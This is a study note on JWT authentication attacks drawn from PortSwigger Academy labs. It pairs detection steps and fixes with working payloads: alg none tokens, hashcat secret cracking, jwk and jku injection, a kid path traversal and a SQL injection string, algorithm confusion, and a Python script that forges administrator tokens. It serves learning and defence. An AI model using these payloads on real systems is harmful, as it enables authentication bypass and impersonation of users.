# JWT attacks

[Back to index](../README.md) | Source: PortSwigger Web Security Academy, *JWT attacks*

Placeholders: `TARGET` is the vulnerable site, `EXPLOIT-SERVER` is a server you control and `JWT` is a complete token.

## Description

A JWT (JSON Web Token) contains data, normally about the user's session. The usual form is signed (JWS) and has three parts in Base64url separated by dots. The encrypted form (JWE) has five and is not covered here.

```text
header.payload.signature
```

| Part | Example | Content |
| --- | --- | --- |
| Header | `{"alg":"RS256","kid":"abc"}` | How it was signed and with which key |
| Payload | `{"sub":"alice","exp":1648037164}` | Data ("claims") |
| Signature | bytes | Proves that nothing has changed |

Anybody can read and change the first two parts. **All the security is in checking the signature.** If the server does it badly, the attacker writes `"sub":"administrator"`.

| Type | Algorithm | Key |
| --- | --- | --- |
| Symmetric | HS256 | The same secret signs and verifies |
| Asymmetric | RS256, PS256, ES256, EdDSA | The private key signs, the public key verifies |

## How to detect it

Look for strings that start with `eyJ` in cookies and in `Authorization: Bearer`. Install the **JWT Editor** extension in Burp.

Test in this order, from simple to complex:

| Step | Test | If it is accepted |
| --- | --- | --- |
| 1 | Change the payload without changing the signature | The signature is not checked |
| 2 | `alg: none` with an empty signature | Unsigned tokens accepted |
| 3 | `hashcat`, if it is HS256 | Weak secret |
| 4 | Embed your public key in `jwk` | The key of the token is trusted |
| 5 | `jku` pointing to your server | Keys from any URL are trusted |
| 6 | `kid` with `../../dev/null` | Path traversal in the key |
| 7 | Change RS256 to HS256 and sign with the public key | Algorithm confusion |

Before starting, check that an invalid token **is rejected** on the page you use: it must require a session.

## How to fix or prevent it

1. Use an updated library, and its **verification** function, not only the decoding one.
2. Fix the permitted algorithms in the code. Do not take them from the token.
3. Use long and random secrets (32 bytes or more), different in each environment.
4. Ignore `jwk`. If you use `jku`, only with an allowlist of hosts.
5. Look for `kid` in a closed list, never as a path or in a concatenated SQL query.
6. Include and check `exp`, `aud` and `iss`. Do not send tokens in the URL.
7. Allow tokens to be revoked, for example when logging out.

Vulnerable:

```javascript
const user = jwt.decode(token);
const user2 = jwt.verify(token, publicKey);
```

The second one is dangerous in old versions of the library, because it accepts the algorithm that the token says.

Fixed:

```javascript
const user = jwt.verify(token, publicKey, {
  algorithms: ['RS256'],
  audience: 'https://app.example.com',
  issuer: 'https://login.example.com'
});
```

## Techniques and payloads

### 1. Signature not checked

**When:** the application only decodes the token.

**Identify:** in the Inspector, change `sub` and send it with the same signature.

```json
{"sub":"administrator"}
```

Lab: JWT authentication bypass via unverified signature (Apprentice)

### 2. Algorithm none

**Header:**

```json
{"alg":"none","typ":"JWT"}
```

**Remove the signature but keep the last dot:** `header.payload.`

If `none` is filtered, try `None`, `NONE` and `nOnE`.

Lab: JWT authentication bypass via flawed signature verification (Apprentice)

### 3. Weak secret

**When:** `alg` is HS256, HS384 or HS512.

```bash
hashcat -a 0 -m 16500 'JWT' jwt.secrets.list
hashcat -a 0 -m 16500 'JWT' jwt.secrets.list --show
```

It runs on your machine: it does not send requests to the site. With the secret, in JWT Editor create a "New Symmetric Key" and put the secret in Base64 in `k`. Then edit and sign.

Lab: JWT authentication bypass via weak signing key (Practitioner)

### 4. Embedded key (`jwk`)

**When:** the server verifies with the key that comes in the token itself.

JWT Editor: "New RSA Key" > Generate. In Repeater, change the payload and use **Attack > Embedded JWK**.

```json
{"alg":"RS256","kid":"my-key","jwk":{"kty":"RSA","e":"AQAB","kid":"my-key","n":"MY-PUBLIC-KEY"}}
```

Both `kid` values must match.

Lab: JWT authentication bypass via jwk header injection (Practitioner)

### 5. Key from a URL (`jku`)

**When:** the server downloads the keys from the address in the token.

**Identify:** put a Collaborator URL in `jku`. If you receive a request, it is also an SSRF.

On your server:

```json
{"keys":[{"kty":"RSA","e":"AQAB","kid":"my-key","n":"MY-PUBLIC-KEY"}]}
```

Header:

```json
{"alg":"RS256","kid":"my-key","jku":"https://EXPLOIT-SERVER/jwks.json"}
```

If there is an allowlist, use the same tricks with URLs as in SSRF.

Lab: JWT authentication bypass via jku header injection (Practitioner)

### 6. Path traversal in `kid`

**When:** the server uses `kid` as a file name and accepts HS256.

`/dev/null` is empty, so the secret is an empty string:

```json
{"alg":"HS256","kid":"../../../../../../../dev/null"}
```

JWT Editor may refuse to sign with an empty key. Use a symmetric key with `"k":"AA=="` (one null byte): HMAC pads short keys with zeros, so the signature is the same. Any file with content you know also works.

If `kid` is searched in a database, try SQL injection to return a key you choose:

```json
{"alg":"HS256","kid":"x' UNION SELECT 'secret'-- -"}
```

Lab: JWT authentication bypass via kid header path traversal (Practitioner)

### 7. Algorithm confusion

**When:** the server uses RS256, but the library accepts the token's algorithm.

**Idea:** if you send HS256, the server uses its **public key** as the HMAC secret. You know the public key, so you can sign.

1. Get the key: `/jwks.json` or `/.well-known/jwks.json`.
2. In JWT Editor, "New RSA Key", paste the JWK, and "Copy Public Key as PEM".
3. Encode the PEM in Base64, and put it in `k` of a new symmetric key.
4. Change `alg` to `HS256`, edit the payload and sign.

The key must be **identical** to the server's, including format and the final line break. If it fails, try without the line break, and with PKCS1.

Lab: JWT authentication bypass via algorithm confusion (Expert)

### 8. Algorithm confusion without a public key

**When:** same as above, but the key is not published.

**Identify:** log in twice to get two tokens, and calculate the key from both signatures:

```bash
docker run --rm -it portswigger/sig2n TOKEN1 TOKEN2
```

It gives several candidate keys, with a test token for each. Send them: the one the server accepts shows the correct key. Continue as in block 7.

Lab: JWT authentication bypass via algorithm confusion with no exposed key (Expert)

### 9. Other headers

In the theory, without a dedicated lab:

- `x5c`: certificate chain. It can allow a self-signed certificate, similar to `jwk`.
- `cty`: content type. If you can already sign tokens, `text/xml` or `application/x-java-serialized-object` can open the way to XXE or deserialization.

## Beyond the Academy

Additions that do not come from the Academy.

### Create tokens without Burp

It only uses the standard library:

```python
import base64, hashlib, hmac, json

def b64(data):
    return base64.urlsafe_b64encode(data).rstrip(b"=")

def make(header, payload, secret=None):
    msg = b64(json.dumps(header).encode()) + b"." + b64(json.dumps(payload).encode())
    if secret is None:
        return (msg + b".").decode()
    return (msg + b"." + b64(hmac.new(secret, msg, hashlib.sha256).digest())).decode()

claims = {"sub": "administrator", "exp": 4102444800}
print(make({"alg": "none"}, claims))
print(make({"alg": "HS256", "kid": "../../../../dev/null"}, claims, b""))
print(make({"alg": "HS256"}, claims, open("public.pem", "rb").read()))
```

### Review the claims

| Test | Fault |
| --- | --- |
| Use an expired token | `exp` is not checked |
| Use the token after logging out or changing the password | No revocation |
| Use the token of another application or environment | `aud` or `iss` not checked |
| Use a refresh token or an email token as the session | Token types mixed |

### `jku` on the same domain

If only the site's own domain is accepted, look for a way of hosting JSON there: a file upload, an open redirect, or an endpoint that reflects content.

### "Psychic signatures"

CVE-2022-21449: Java 15 to 18 without patches accepted an ECDSA signature with r = 0 and s = 0. In a JWT with ES256, it is 64 zero bytes in Base64url. JWT Editor includes this attack.

### Tools

```bash
python3 jwt_tool.py JWT -M at -t https://TARGET/api/me -rh "Authorization: Bearer JWT"
```

It sends many requests: limit the scope.

### Avoiding false positives

- Reading the payload is not a vulnerability: it is not encrypted. It is only a problem if it contains secrets.
- If the server responds 200 with an invalid token, check that the page really requires a session.
- `alg: none` in the token means nothing until the server accepts **changed** claims.

## Review questions

Self-check questions on the causes, limits and defences of this topic. Click one to see its answer.

<details>
<summary>Why does algorithm confusion work, and why does fixing the algorithm stop it?</summary>

The library receives one key and lets the token choose how to use it. With `HS256`, the RSA public key becomes an HMAC secret that the attacker also knows. If the server accepts only `RS256`, the public key is never used as a secret.

</details>

<details>
<summary>Why does a key made of one null byte work when <code>kid</code> points to <code>/dev/null</code>?</summary>

The server reads an empty file, so its secret is an empty string. HMAC pads keys shorter than the block size with zero bytes. An empty key and a null byte become the same block, and the signatures match.

</details>

<details>
<summary>What is the risk of sharing an <code>HS256</code> secret between several services?</summary>

Every service that can verify tokens can also create them, so compromising the least protected one is enough to impersonate any user everywhere. With an asymmetric algorithm, only the issuer has the private key.

</details>

<details>
<summary>How can a stateless token be revoked before it expires?</summary>

It cannot, without adding some state. Common options are a short lifetime with a revocable refresh token, a list of rejected `jti` values, or a session version per user that is checked in each request. Each one trades part of the stateless design for control.

</details>
